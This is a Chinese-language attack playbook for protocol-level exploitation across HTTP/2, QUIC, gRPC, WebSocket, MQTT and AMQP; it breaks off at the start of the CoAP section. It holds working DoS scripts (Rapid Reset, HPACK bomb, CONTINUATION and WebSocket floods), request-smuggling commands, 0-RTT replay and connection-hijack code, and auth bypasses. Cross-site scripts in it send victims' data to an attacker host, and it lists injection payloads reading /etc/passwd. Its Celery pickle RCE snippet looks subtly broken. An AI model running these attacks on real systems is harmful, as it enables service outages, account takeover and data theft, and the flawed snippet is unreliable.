# PROTOCOL-ATTACKS — 协议层专项攻击作战卡

> **本卡定位**：攻击面下沉到 L4–L7 协议自身——HTTP/2 流与头压缩、HTTP/3/QUIC 握手与连接标识、gRPC 帧与反射、WebSocket 握手、MQTT/AMQP/CoAP 消息总线、LDAP 过滤器、SMTP/IMAP 命令、RADIUS/TACACS+/802.1X 认证报文。
> **使用位置**：端口与服务指纹确认后的第二跳；应用层解析差异走 `web-advanced`，内网协议横向走 `internal-protocol`，投递侧走 `edge-social`。
> **粒度约定**：每条 = **构造**（可复制命令/原始帧，含字节布局）+ **工具**（真实二进制与参数）+ **判据**（成功与失败各自的可观测标志）。

**目录**：一、HTTP/2 · 二、HTTP/3 与 QUIC · 三、gRPC · 四、WebSocket · 五、MQTT/AMQP/CoAP · 六、LDAP · 七、SMTP/IMAP/POP3 · 八、RADIUS/TACACS+/802.1X · 九、检测对照 · 十、分工与端口速查
***
## 一、HTTP/2

指纹三件套：ALPN 含 `h2`、SETTINGS 帧、`nghttp -nv` 出完整帧时间线；三件套齐了下面的手法才有落点。

### 1. Rapid Reset（CVE-2023-44487）

**构造**：一个 `HEADERS` 打开流，紧跟 `RST_STREAM(CANCEL=0x8)` 关流；客户端成本约 20 字节，服务端已完成 HPACK 解码、路由匹配、handler 分配、上游连接申请才处理 reset 释放，放大 100–200×。关键是让对端先干活：`:path` 用能触发后端调用的真业务路径。

```python
# rapid_reset.py  pip install h2   用法: python3 rapid_reset.py target 443 200000
import socket, ssl, sys, time, h2.connection as h2c, h2.config, h2.events
H, P, TOTAL = sys.argv[1], int(sys.argv[2] or 443), int(sys.argv[3] or 200000)
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["h2"]); s = ctx.wrap_socket(socket.create_connection((H, P)), server_hostname=H)
c = h2c.H2Connection(config=h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
c.initiate_connection(); s.sendall(c.data_to_send()); sent, t0 = 0, time.time()
while sent < TOTAL:
    for _ in range(200):
        sid = c.get_next_available_stream_id()
        c.send_headers(sid, [(":method","POST"),(":path","/api/search?q=1"),(":scheme","https"),
                             (":authority",H),("content-type","application/json"),("content-length","2")])
        c.send_data(sid, b"{}"); c.reset_stream(sid, error_code=8); sent += 1     # 0x8 = CANCEL
    s.sendall(c.data_to_send()); s.settimeout(0.05)
    try:
        c.receive_data(s.recv(1 << 16))
        if any(isinstance(e, h2.events.ConnectionTerminated) for e in c.events): sys.exit("[GOAWAY]")
    except (socket.timeout, ssl.SSLWantReadError): pass
    if sent % 20000 == 0: print(sent, f"{sent/(time.time()-t0):.0f}/s")
```
```bash
h2load -n 10000 -c 10 -m 100 https://target/api/search?q=1; curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' https://target/
```
**工具**：`h2load`（基线）、`nghttp -nv`（帧计数）、上面的 `h2` 脚本（攻击本体）｜ **判据**：窗口内 `h2load` p99 涨 10× 以上、req/s 掉一个数量级，服务端 RSS 阶梯上涨且 reset 后不回落、上游连接池 `in-use` 打满；收到 `GOAWAY 0xb`（ENHANCE_YOUR_CALM）或 `REFUSED_STREAM` 连片 = 已打补丁（nginx ≥1.25.3、httpd ≥2.4.58、Go ≥1.21.3），SETTINGS 里 `MAX_CONCURRENT_STREAMS` 被压到 100 也是补丁迹象。

### 2. HPACK 炸弹（压缩比攻击）

**构造**：先把动态表塞满——表大小由 `SETTINGS_HEADER_TABLE_SIZE` 决定（默认 4096），单条 header 做 4000 字节刚好占满一条；之后在同一 HEADERS 块里重复引用，1–2 字节索引展开成 4 KB，16 KB 帧（`MAX_FRAME_SIZE`）塞约 8000 引用 → 展开约 32 MB header 列表，每流一次全量驻留。

```python
big = ("x-pad", "A" * 4000); base = [(":method","GET"),(":path","/"),(":scheme","https"),(":authority",H)]
for _ in range(3): c.send_headers(c.get_next_available_stream_id(), base + [big], end_stream=True)   # 前 2 次字面量, 之后走索引
s.sendall(c.data_to_send())
for _ in range(200): c.send_headers(c.get_next_available_stream_id(), base + [big]*8000, end_stream=True); s.sendall(c.data_to_send())
# 校验编码器在用索引: python3 -c "import hpack;e=hpack.Encoder();[e.encode([('x-pad','A'*4000)]) for _ in range(4)];print(len(e.encode([('x-pad','A'*4000)]*100)))"  → 100~200
```
**工具**：`hpack`（构造校验）、`nghttp -nv`、`h2load` ｜ **判据**：单请求 2 ms → 数百 ms，worker 单核 100%，`perf top` 里 `nghttp2_hd_inflate` 占顶；拒收信号是 Go `request header too large`（`MaxHeaderBytes` 1 MB）、Envoy `431` + `max_request_headers_kb`（默认 60）、Node `HPE_HEADER_OVERFLOW`；SETTINGS 里 `HEADER_TABLE_SIZE=0` 则炸弹失效，转 3。

### 3. H2.CL / H2.TE 走私（与 web-advanced 卡的差异点）

`web-advanced` 打 v1.1 解析器的 CL/TE 之争；本节打 **h2 → v1.1 降级翻译层**——RFC 9113 §8.2.6 禁止 h2 头出现 `transfer-encoding`、`content-length` 只当提示，而 nginx、HAProxy、Envoy 往下游拼包时会**重新生成** v1.1 头，缺口就在这里。H2.CL 用 `content-length: 0` 配 DATA 里的第二个请求；H2.TE 用 `transfer-encoding: chunked` 让前端重封 chunked body。

```bash
printf 'GET /admin HTTP/1.1\r\nHost: target\r\nX-Ignore: pad\r\n\r\n' > smuggle.txt; printf '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n' > chunk.bin
nghttp -H ':method: POST' -H ':path: /' -H ':authority: target' -H 'content-length: 0' -d smuggle.txt https://target/
curl -sv --http2 https://target/ -H 'transfer-encoding: chunked' -H 'content-length: 6' --data-binary @chunk.bin
curl -sv --http2 https://target/ -H 'Transfer-Encoding: chunked' --data-binary @chunk.bin    # 大小写混淆
curl -sv --http2 https://target/ -H 'transfer-encoding: xchunked' --data-binary @chunk.bin   # 只做精确匹配的翻译器
nghttp -H ':method: GET' -H ':path: http://backend-internal/admin' -H ':authority: target' https://target/   # absolute-form
python3 h2csmuggler.py -x https://target/ --test; python3 h2csmuggler.py -x https://target/ -r http://127.0.0.1:8080/admin -H 'X-Forwarded-For: 127.0.0.1'
```
**工具**：`nghttp`、`curl --http2`、`h2csmuggler`（h2c 升级隧道）、Burp HTTP/2 面板（`Convert to HTTP/1.1` 改包后 `Send`）｜ **判据**：同一 h2 连接上第二个响应是 `/admin`；`nghttp -nv` 出现两个 `:status` 而 `curl -sv` 只报一个；前端 access log 一条、后端两条同 URI（`request_time` 差 <5 ms）；`101` + `HTTP2-Settings` = h2c 前提成立；前端回 `400 invalid transfer-encoding` 则该跳严格，换 absolute-form。

### 4. 流状态机滥用（半关闭 / 窗口 / CONTINUATION）

**构造**：①半关闭占坑：HEADERS 不置 `END_STREAM`，服务端进 `half-closed(remote)` 并为响应留缓冲，铺满 `MAX_CONCURRENT_STREAMS` 后正常用户新流被拒；②窗口操纵：`SETTINGS_INITIAL_WINDOW_SIZE` 设 `0x7fffffff`（2 GB−1）逼服务端按 2 GB 预留，连接级窗口压到 0 让整条连接停摆；③CONTINUATION Flood（CVE-2024-27316 httpd、CVE-2024-24549 Tomcat）：HEADERS 不置 `END_HEADERS`，连续发 `CONTINUATION`（type=0x9），服务端为拼完整 header block 无限扩容；④PRIORITY 树抖动：反复发 `PRIORITY`（type=0x2，payload = E(1)+dep(4)+weight(1)）重排依赖树。

```python
for _ in range(1000):                             # ① 铺满并发流, 一个字节 body 都不发
    c.send_headers(c.get_next_available_stream_id(),
        [(":method","POST"),(":path","/api/x"),(":scheme","https"),(":authority",H)], end_stream=False)
c.update_settings({h2.settings.SettingCodes.INITIAL_WINDOW_SIZE: 0x7fffffff}); c.increment_flow_control_window(0x7fffffff); s.sendall(c.data_to_send())  # ②
import socket                                     # ③ 帧头 9 B = 3B 长度 + 1B 类型 + 1B flags + 4B stream id(R 位 0)
s = socket.create_connection((H, 80)); s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + b"\x00\x00\x00\x04\x00\x00\x00\x00\x00")
sid = 1; s.sendall(b"\x00\x00\x01\x01\x00" + sid.to_bytes(4,"big") + b"\x82")   # HEADERS, END_HEADERS=0
for _ in range(100000): s.sendall(b"\x00\x40\x00\x09\x00" + sid.to_bytes(4,"big") + b"\x00"*16384)
```
**工具**：`nghttp -nv`（帧级观察）、`h2spec`（一致性反证：全绿说明服务端对非法帧宽容）、自写帧脚本 ｜ **判据**：新流被 `REFUSED_STREAM`/`GOAWAY(0xb)` 拒而攻击连接存活 = 占坑生效；CPU 与内存随 CONTINUATION 帧数线性上升，`nghttp2_session_mem_recv` 返回 `NGHTTP2_ERR_HEADER_COMP`，httpd 出 `AH` header 错误；`h2load -c 1 -m 1` 攻击期间超时 = 连接级窗口被打死。

### 5. HTTP/2 工具链（h2spec / nghttp / h2csmuggler）

```bash
h2spec -h target -p 443 -t -k -o 2; h2spec -h target -p 443 -t -k http2/6.9.2    # 全量 / 单条(非法 SETTINGS)
h2spec -h target -p 443 -t -k generic/3.5; h2spec -h target -p 80 generic/3.5    # 帧长度与流状态 / h2c 明文
nghttp -nv https://target/; nghttp -nv -H ':path: /admin' -H 'x-forwarded-host: internal' https://target/
```
**工具**：`h2spec`、`nghttp` ｜ **判据**：`h2spec` 全绿 + ALPN=`h2` + h2c 升级回 `101`，三件套齐 = 走私面与状态机面同时打开；单条红（尤其 6.x 流状态、8.x 头字段）直接对应本节 1–4 的入口。
***
## 二、HTTP/3 与 QUIC

QUIC 走 UDP 443、内置 TLS 1.3；抓包先导密钥，客户端 `--secrets-log`，服务端侧配 `SSLKEYLOGFILE`。

### 6. QUIC 的 0-RTT 重放

**构造**：`NewSessionTicket` 下发后客户端持 PSK，0-RTT 早期数据无抗重放保证（RFC 9001 §9.2 把责任推给应用层）；同一票据 + 同一份 0-RTT 请求在 N 条新连接上重发 N 次，重复领券、重复下单、重复计费扣减全部成立。

```python
# pip install aioquic
import asyncio, ssl
from aioquic.asyncio.client import connect
from aioquic.h3.connection import H3Connection
from aioquic.quic.configuration import QuicConfiguration
REQ = [(b":method", b"POST"), (b":scheme", b"https"), (b":authority", b"target"),
       (b":path", b"/api/coupon/redeem"), (b"content-type", b"application/json")]
BODY = b'{"coupon":"WELCOME2026"}'
async def attempt(ticket, tag):
    cfg = QuicConfiguration(is_client=True, alpn_protocols=["h3"], verify_mode=ssl.CERT_NONE)
    cfg.session_ticket = ticket                     # 复用同一张 0-RTT 票据
    async with connect("target", 443, configuration=cfg) as proto:
        h3 = H3Connection(proto._quic); sid = proto._quic.get_next_available_stream_id()
        h3.send_headers(sid, REQ + [(b"content-length", str(len(BODY)).encode())])
        h3.send_data(sid, BODY, end_stream=True); proto.transmit(); await asyncio.sleep(1.0)
ticket = open("ticket.bin", "rb").read()
asyncio.run(asyncio.gather(*[attempt(ticket, i) for i in range(20)]))
```
```bash
python3 -m aioquic.examples.http3_client --no-verify --secrets-log keys.log --qlog-dir ./qlog https://target/
tcpdump -i eth0 -s0 -w h3.pcap 'udp port 443'        # keys.log 配进 Wireshark 的 TLS 预主密钥日志
python3 -c "
from scapy.all import rdpcap,UDP,IP,send
pkts=[p for p in rdpcap('h3.pcap') if p.haslayer(UDP) and p[UDP].dport==443][:3]
for i in range(20):
 for p in pkts: q=p.copy(); q[UDP].sport=40000+i; q[IP].id=i*7; send(q,verbose=0)"    # 报文级重放
```
**工具**：`aioquic`（脚本化重放）、`quiche-client --session-ticket`（报文级重放）、`scapy`/`tcpreplay` ｜ **判据**：业务成功次数 = 重放次数（20 次 200、20 张券）= 幂等缺口成立；qlog 出现 `0rtt_rejected`/`retry` 或第二次回退 1-RTT = 有票据单次缓存；同票据第二次 `early_data` 为 false 则改用 7。

### 7. HTTP/3 迁移攻击（connection migration 劫持）

**构造**：QUIC 用 CID 而非四元组定位连接，客户端换网（NAT rebinding）时服务端跟着迁移；路径上有短头包（首字节 bit7=0）时，用同一 DCID 从自己地址重放一个已加密的 1-RTT 包——不需解密，只改 IP/UDP 源——服务端发 `PATH_CHALLENGE` 校验新路径，多数栈在第一个能解密的包到达后就切路径，下行流量改投攻击者地址：劫持或定向打死。

```python
from scapy.all import rdpcap, UDP, IP, send
cand = [p for p in rdpcap("h3.pcap") if p.haslayer(UDP) and p[UDP].dport == 443 and bytes(p[UDP].payload)[0] & 0x80 == 0]
p = cand[-1].copy(); p[IP].src = "10.13.37.9"; p[UDP].sport = 55555; send(p, iface="eth0", verbose=0)
```
```bash
tcpdump -ni eth0 'udp port 443 and host 10.13.37.9'      # 出现下行包 = 迁移被接受
python3 -c "import json;d=json.load(open('qlog/target.qlog'));print([e[2] for e in d['events'] if e[2].startswith(('path_','connection_id'))][:40])"
```
**工具**：`scapy`（改源地址重放）、`quiche-client`（`--source-address` 模拟迁移）、`qlog`（路径事件）｜ **判据**：伪造源地址收到服务端下行包 = 劫持成立；qlog `path_challenge` 后 `path_assigned`、旧路径 `path_abandoned`；transport params 有 `disable_active_migration` = 迁移被禁，改打换网瞬间的两包窗口；LB 只按四元组转发时迁移失败直接断连，这是"LB 不解析 QUIC"的指纹。

### 8. QUIC 工具链（quiche / aioquic / h3spec）

```bash
cargo install --path . --example quiche-client
quiche-client --no-verify --dump-responses /tmp 'https://target/'; quiche-client --no-verify --wire-version 1 --idle-timeout 5000 'https://target/'
quiche-client --no-verify --session-ticket ticket.bin 'https://target/api/x'
python3 -m aioquic.examples.http3_client --no-verify --qlog-dir ./qlog -v https://target/; python3 -m aioquic.examples.http3_client --no-verify -d '{"a":1}' https://target/api
h3spec --host target --port 443 --sni target; h3spec --host target --port 443 --sni target --test-case 6
```
**工具**：`quiche-client`、`aioquic`、`h3spec` ｜ **判据**：`h3spec` 报 failed 的用例 = 服务端接受非法帧序列（控制流顺序、未知帧、GOAWAY 后继续发）；`--secrets-log` 解出 HTTP/3 明文后 Wireshark 里 `Follow > HTTP/3 Stream` 可读全部业务。

### 9. 检测难点：UDP 443 在很多环境被放行

边界设备与 WAF 的规则集以 TCP 443 的 v1.1/h2 为主，UDP 443 经常整段放行；HTTP/3 的路径、UA、body 全在加密载荷里，明文规则一条都不命中。Zeek 要 `base/protocols/quic` 加 `conn.log` 的 `proto=udp, id.resp_p=443` 组合，Suricata ≥6 要显式开 `app-layer.protocols.quic`，JA3 对 QUIC 无效、改看 JA4-QUIC 或 `initial` 包指纹。

```bash
curl -sS --http3 -o /dev/null -w 'h3 %{http_code} %{time_total}\n' https://target/admin; curl -sS --http2 -o /dev/null -w 'h2 %{http_code} %{time_total}\n' https://target/admin; nmap -sU -p 443 --reason -Pn target
```
**工具**：`curl --http3`、`nmap -sU` ｜ **判据**：同路径 h3 200 而 h2 403 = 规则绕过成立；`nmap -sU` 只给 `open|filtered` 但 `curl --http3` 有响应 = 探测层不识别 QUIC，可当隐蔽通道；IDS 只见 `udp 443` 无应用层事件 = 检测是盲的。
***
## 三、gRPC

gRPC = HTTP/2 + protobuf + 约定头（`content-type: application/grpc`、`te: trailers`）；50051 是惯例，不等于只有 50051。

### 10. 反射枚举

```bash
grpcurl -plaintext target:50051 list; grpcurl -plaintext target:50051 list pkg.UserService
grpcurl -plaintext target:50051 describe pkg.UserService; grpcurl -plaintext target:50051 describe pkg.UserService.GetUser
grpcurl -plaintext -d '{"id":1}' target:50051 pkg.UserService/GetUser
grpcurl -plaintext -d '{"name":"admin","role":"ADMIN"}' target:50051 pkg.UserService/CreateUser
grpcurl -plaintext -d '{"room":"a"}' target:50051 pkg.ChatService/Subscribe       # 流式
```
未开反射的替代路（`grpc-ecosystem` 与官方工具）：
```bash
grpcurl -plaintext -d '{"service":""}' target:50051 grpc.health.v1.Health/Check   # 健康检查常单独开启
grpc_cli ls target:50051 -l; grpc_cli call target:50051 pkg.UserService/GetUser 'id: 1'    # grpc/grpc 自带
grpcurl -plaintext -import-path ./protos -proto user.proto target:50051 list      # 自带 proto 直连
grpcurl -plaintext -protoset-out desc.bin target:50051 describe pkg.UserService; grpcurl -plaintext -protoset desc.bin target:50051 list
grpcui -plaintext -proto ./protos/user.proto target:50051                          # 浏览器点方法
```
**工具**：`grpcurl`、`grpc_cli`、`grpcui` ｜ **判据**：`list` 出服务名、`describe` 出字段类型与 `repeated`/`oneof` = 反射开；报 `server does not support the reflection API` 转 11；`Unimplemented` 但 `Health/Check` 回 `SERVING` = 反射被单独关掉，服务活着。

### 11. Proto 逆向（反射 / 二进制）

```bash
grpcurl -plaintext -proto-out-dir ./protos target:50051 describe pkg.UserService   # 从反射导出
protoc --proto_path=./protos --descriptor_set_out=user.pb user.proto               # 编译验证
protodump ./svc-binary -o ./protos; protodump ./svc-binary --type go -o ./protos   # 从二进制提 descriptor
strings -n 6 ./svc-binary | grep -aE '\.proto$|proto3|google\.protobuf' | sort -u; go tool nm ./svc-binary | grep -i proto
readelf -p .rodata ./svc-binary | grep -a '\.proto'; unzip -p app.jar BOOT-INF/classes/proto/user.proto > user.proto
protoc --decode_raw < msg.bin                                                     # 只有 wire 数据时猜字段号
```
**工具**：`protodump`、`protoc --decode_raw`、`strings`/`readelf`/`go tool nm`、`unzip` ｜ **判据**：`protoc` 编译通过且 `grpcurl -proto` 返回业务字段 = proto 完整；只有 `--decode_raw` 出 `1: "admin" 2: 3` = 缺字段名，按 12 用元数据补语义；`protodump` 出多文件说明依赖链完整，可重建整套 API。

### 12. 认证与元数据（mTLS 绕过）

```bash
grpcurl -plaintext -H 'authorization: Bearer eyJhbGciOi...' -d '{}' target:50051 pkg.UserService/Me
grpcurl -cacert ca.pem -cert client.pem -key client.key -d '{}' target:50051 pkg.UserService/Me
grpcurl -insecure -d '{}' target:50051 pkg.UserService/Me                      # 只验服务端、不校 CN
grpcurl -insecure -authority internal.svc:50051 target:443 pkg.UserService/Me   # 打后端 listener
grpcurl -plaintext -H 'x-forwarded-user: admin' -H 'x-user-id: 1' -H 'grpcgateway-user: admin' -H 'x-envoy-original-path: /admin' -d '{}' target:50051 pkg.AdminService/ListUsers
python3 -c "import base64,json;b=lambda d:base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).rstrip(b'=').decode();print(b({'alg':'none','typ':'JWT'})+'.'+b({'sub':'admin','role':'admin','exp':9999999999})+'.')"
```
mTLS 四条绕法：①ingress 校验、后端明文，`-authority` 直连 Pod IP；②`grpc.ssl_target_name_override` 与证书 CN 不一致但服务端只验客户端证书时仍能通话；③客户端证书从 K8s Secret、镜像层 `/etc/certs/tls.crt`、CI 变量取；④JWT 侧 `alg:none`、`kid` 塞 `../../dev/null`、HS256 拿公钥当密钥。
**工具**：`grpcurl`、`openssl`、`jwt_tool` ｜ **判据**：`Unauthenticated(16)` 与 `PermissionDenied(7)` 分开看——前者无凭据、后者凭据有效但角色不够，两者都出现说明认证与鉴权是两道关卡；注入内部头后 200 且 `role` 变化 = 元数据信任链断；`-authority` 改了结果不变 = 无 host 校验，可打多租户越界。

### 13. gRPC-Web 的攻击（浏览器侧）

浏览器只能发 `application/grpc-web+proto`，消息体 = 5 字节前缀（1 B 压缩标志 + 4 B 大端长度）+ protobuf，文本模式 `application/grpc-web-text` 再套 base64；Envoy 的 `grpc_web` filter 收到后转明文 h2 打后端，前端 WAF 只看得到一次 POST。

```bash
printf '\x00\x00\x00\x00\x0b\x0a\x09\x08\x01\x12\x05admin' > body.bin; base64 -w0 body.bin > body.b64
curl -sS -D - -X POST 'https://target/pkg.UserService/GetUser' -H 'content-type: application/grpc-web+proto' -H 'x-grpc-web: 1' -H 'x-user-agent: grpc-web-javascript/0.1' -H 'origin: https://evil.example' --data-binary @body.bin | xxd | head -30
curl -sS -X POST 'https://target/pkg.UserService/GetUser' -H 'content-type: application/grpc-web-text' --data-binary @body.b64     # 文本模式
curl -sS -N -X POST 'https://target/pkg.ChatService/Subscribe' -H 'content-type: application/grpc-web+proto' -H 'x-grpc-web: 1' --data-binary @body.bin | xxd | head -60
```
跨站利用（CORS 三头齐全即可带 cookie 打 gRPC，trailer 在 body 尾部、`0x80` 标志帧带 `grpc-status`）：
```html
<script>
fetch('https://target/pkg.UserService/GetUser',{method:'POST',credentials:'include',
 headers:{'content-type':'application/grpc-web+proto','x-grpc-web':'1','x-user-agent':'grpc-web-javascript/0.1'},
 body:new Uint8Array([0,0,0,0,11,10,9,8,1,18,5,97,100,109,105,110])})
.then(r=>r.arrayBuffer()).then(b=>{new Image().src='https://attacker/?d='+btoa(String.fromCharCode(...new Uint8Array(b)))});
</script>
```
**工具**：`curl` + `xxd`、Burp（改 body 里的 JSON 段）、`grpcui` ｜ **判据**：响应尾部有 `0x80` 标志 trailer 帧且 `grpc-status: 0`；`Allow-Origin` 回显 `https://evil.example` + `Allow-Credentials: true` + `Allow-Headers` 含 `x-grpc-web`，三条齐 = 跨站可打；`Origin` 被拒但 `null` 或子域放行 = 白名单可绕。

### 14. gRPC 工具（grpcurl / grpcui / ghz）

```bash
ghz --insecure --proto ./protos/user.proto --call pkg.UserService/GetUser -d '{"id":1}' -c 50 -n 20000 -z 60s --timeout 3s --rps 2000 --skipTLS target:50051
ghz --insecure --proto ./protos/user.proto --call pkg.UserService/GetUser -d '{"id":1}' --format csv -o report.csv target:50051
grpcui -plaintext -proto ./protos/user.proto target:50051; for i in $(seq 1 200); do grpcurl -plaintext -d "{\"id\":$i}" target:50051 pkg.UserService/GetUser 2>/dev/null; done
```
**工具**：`ghz`（gRPC 压测）、`grpcui`、`grpcurl` ｜ **判据**：ghz 里 `Unavailable` 飙升而 `DeadlineExceeded` 不动 = 连接层限流；`ResourceExhausted` 连片 = 服务端配额打满，可当 DoS 面；单字段 `seq` 枚举出现 `NotFound` 与 200 混排 = 对象级越权可枚举。
***
## 四、WebSocket

握手是 v1.1 的 `Upgrade`，之后是帧流；`101` 之后没有同源策略，全靠服务端自己校验 `Origin`。

### 15. 握手劫持（CSWSH）

cookie 认证 + 服务端不校验 `Origin` = 任意站点代受害者建连。

```html
<!-- cswsh.html 放到攻击者域 -->
<script>
const ws = new WebSocket('wss://target/ws');                 // 浏览器自动带 target 的 cookie
ws.onopen = () => ws.send(JSON.stringify({op:'get_profile'}));
ws.onmessage = e => new Image().src = 'https://attacker/?d=' + encodeURIComponent(e.data);
</script>
```
```bash
websocat -v wss://target/ws; websocat -v -H='Origin: https://evil.example' -H='Cookie: session=<victim>' wss://target/ws
websocat -v -H='Origin: null' wss://target/ws; websocat -v -H='Sec-WebSocket-Protocol: graphql-ws' wss://target/ws
```
**工具**：`websocat`、Burp（Proxy > WebSockets history）、浏览器控制台 ｜ **判据**：伪造 Origin 仍 `101` 且能收业务消息 = CSWSH 成立；`Sec-WebSocket-Protocol` 任意值被接受 = 后端按子协议选信任逻辑，再试 `admin`/`internal`；`Origin` 被拒但 `null` 通过 = 沙箱 iframe 可绕。

### 16. 消息层注入

握手之后所有输入都在帧里，注入点按后端分四类：JSON 字段进 SQL/模板/命令、类型混淆撞 ORM、protobuf 字段号与类型操纵、前端把消息体直接 `innerHTML`。

```bash
websocat -t ws://target/ws <<'EOF'
{"op":"join","room":"x\" OR 1=1--"}
{"op":"search","q":"${7*7}"}
{"op":"fetch","path":"../../../../etc/passwd"}
{"op":"exec","cmd":"ping -c1 127.0.0.1;id"}
{"id":[1],"op":"get"}
{"id":{"$ne":null},"op":"get"}
EOF
websocat -b ws://target/ws < msg.bin        # 二进制帧, 用 protoc --decode_raw 对照
```
protobuf 侧四个手法：字段号复用（同一号既当 string 又当 int）、`unknown fields` 透传（服务端原样转给下游）、`oneof` 越界写、整数边界（`{"id":18446744073709551615}` 溢出回绕）；前端信任类：`<img src=x onerror=alert(1)>` 进昵称，服务端广播后在别的客户端执行。
**工具**：`websocat`、`protoc --decode_raw`、Burp Repeater ｜ **判据**：返回含 SQL 报错、`49`、`root:x:0:0` = 注入闭环；`${7*7}` 变 `49` = 模板注入；`Cannot decode`/`Invalid wire type` = 字段号或类型边界；弹窗 = 存储型 XSS 在消息通道。

### 17. `ws` 的 DoS（大帧 / 无限帧 / 压缩炸弹）

```python
import asyncio, websockets
async def main():                                 # a) 大帧: 单帧 8 MB, 顶 max frame / max message
    async with websockets.connect("ws://target/ws", max_size=None) as ws:
        while True: await ws.send(b"A" * (8 << 20))
async def bomb():                                 # c) permessage-deflate: 10 MB 全 A 文本压到 ~10 KB
    async with websockets.connect("ws://target/ws", extensions=[websockets.extensions.PerMessageDeflate()]) as ws:
        for _ in range(50): await ws.send("A" * (10 << 20))
```
```python
import socket, base64, os                         # b) 无限帧: opcode=0x2 + FIN=0, 长度报 1 TB 慢慢喂
s = socket.create_connection(("target", 80))
s.sendall(b"GET /ws HTTP/1.1\r\nHost: target\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: " + base64.b64encode(os.urandom(16)) + b"\r\nSec-WebSocket-Version: 13\r\n\r\n")
s.recv(4096)
while True: s.sendall(b"\x02\xff" + (2**40).to_bytes(8,"big") + b"A"*65536)
```
**工具**：`websocat -b`（二进制）、`python -m websockets`、Burp WebSocket 面板（帧级重放）｜ **判据**：服务端 RSS 台阶上升、`101` 后长时间无 `close` 帧 = 缓冲在长；`1009 Message too big` = 有帧上限，改走压缩炸弹；`1011 Internal Error` + 进程重启 = 已打崩，配 15 的 CSWSH 可做定点踢人。

### 18. 工具（websocat / Burp）

```bash
websocat -v --text wss://target/ws; websocat -t ws://target/ws     # 观察帧头 / 交互
websocat -b ws://target/ws < payload.bin                            # 二进制帧
websocat -H='Cookie: session=x' --ws-c-uri=wss://target/ws ws-l:127.0.0.1:9000    # 本地转发
```
Burp：`Proxy > WebSockets history` 看帧序列 → 右键 `Send to Repeater` → 帧可单条手改后 `Send`，切换 text/binary 直接改 opcode。**判据**：改帧后有响应 = 帧级可编辑；`1009`/`1011` 断开码记下服务端上限，是后续压测的边界参数。
***
## 五、MQTT / AMQP / CoAP

共同特点：默认无鉴权加主题即权限；端口 MQTT 1883/8883、AMQP 5672/15672、CoAP 5683/5684。

### 19. MQTT

```bash
mosquitto_sub -h target -p 1883 -t '#' -v -d; mosquitto_sub -h target -p 1883 -t '$SYS/#' -v        # 匿名泛订阅 / broker 指标
mosquitto_sub -h target -p 1883 -t '$SYS/broker/version' -C 1; mosquitto_sub -h target -p 1883 -u user -P pass -t 'devices/+/state' -v
mosquitto_pub -h target -p 1883 -t 'devices/123/cmd' -m '{"relay":1}' -q 1 -d; mosquitto_pub -h target -p 1883 -t 'cmd/broadcast' -m 'reboot' -r
mosquitto_pub -h target -p 8883 --cafile ca.pem -t 'x' -m 'y'; mosquitto_pub -V 5 -h target -t 'internal/alarm' -m 'x' -q 1 -d 2>&1 | grep -iE 'reason|PUBACK'
```
MQTT 5 reason code 侧信道：`0x00` 成功 / `0x10` 无匹配订阅者 / `0x87` 未鉴权；用 `0x87` 与 `0x10` 的差异反推主题是否落在 ACL 覆盖范围内，再用 `+`/`#` 逐层定位真实主题名。
```
$ mqtt-pwn
mqtt-pwn> connect -h target -p 1883
mqtt-pwn> discovery; mqtt-pwn> brute -u users.txt -p pass.txt
mqtt-pwn> sub -t '#'; mqtt-pwn> pub -t 'cmd/all' -m 'reboot'
```
**工具**：`mosquitto_sub`/`mosquitto_pub`（`-V 5` 拿 reason code）、`mqtt-pwn`、`nmap -p1883 --script mqtt-subscribe` ｜ **判据**：`#` 能订到业务主题 = 无 ACL；`CONNACK 0x00` 加匿名 = 未鉴权接入；`$SYS/broker/version` 回显版本 = 对应 CVE 面；`PUBACK 0x10/0x87` 差异 = 主题枚举通道；控制主题发布后设备状态位翻转 = 物理影响闭环。

### 20. AMQP（RabbitMQ 5672 / 面板 15672）

`guest/guest` 默认只允许本机（`loopback_users`），走跳板机 127.0.0.1 或找管理面板。

```bash
ssh -L 5672:127.0.0.1:5672 user@target                          # 源地址变 127.0.0.1
amqp-declare-queue -u amqp://guest:guest@127.0.0.1:5672/%2f -q probe; amqp-publish -u amqp://guest:guest@127.0.0.1:5672/%2f -r 'tasks' -b '{"task":"x"}'
amqp-get -u amqp://guest:guest@127.0.0.1:5672/%2f -q 'tasks'; amqp-consume -u amqp://guest:guest@127.0.0.1:5672/%2f -q 'tasks' cat
amqp-publish -u amqp://admin:pass@target:5672/%2f -r 'routing.key' -b '{"cmd":"id"}'
curl -s -u guest:guest http://target:15672/api/overview | jq '.rabbitmq_version,.object_totals'; curl -s -u guest:guest http://target:15672/api/queues | jq '.[] | {name,messages,consumers}'
curl -s -u guest:guest http://target:15672/api/definitions | jq '.users'      # 含 password_hash
curl -s -u guest:guest -X POST http://target:15672/api/queues/%2F/tasks/get -H 'content-type: application/json' -d '{"count":10,"ackmode":"ack_requeue_true","encoding":"auto"}' | jq '.[].payload'
rabbitmqadmin -H target -u guest -p guest list queues name messages consumers
```
Celery worker 消费 pickle 序列化任务，往队列塞一条即等价 RCE：
```bash
python3 -c "
import pickle,base64
class E:
    def __reduce__(self):
        import os; return (os.system,('id > /tmp/pwned',))
print(base64.b64encode(pickle.dumps({'task':'x','id':'1','args':[],'kwargs':{},'retries':0})))" > body.txt
amqp-publish -u amqp://guest:guest@127.0.0.1:5672/%2f -r 'celery' --content-type application/x-python-serialize -b "$(cat body.txt)"
```
**工具**：`amqp-utils`（`amqp-publish`/`amqp-get`/`amqp-consume`/`amqp-declare-queue`）、`rabbitmqadmin`、管理面板 REST ｜ **判据**：`/api/overview` 200 且 `guest` 可读 = 管理面未加固；`amqp-get` 取到含内部令牌、手机号的消息 = 数据面裸奔；`/api/definitions` 出 `password_hash` = 可离线撞；`amqp-declare-queue` 成功 = 有 configure 权限，可建队列做投毒。

### 21. CoAP（5683 / DTLS 5684）

```bash
coap-client -m get coap://target/.well-known/core; coap-client -m get coap://target:5683/sensors/temp -v 6      # 资源清单
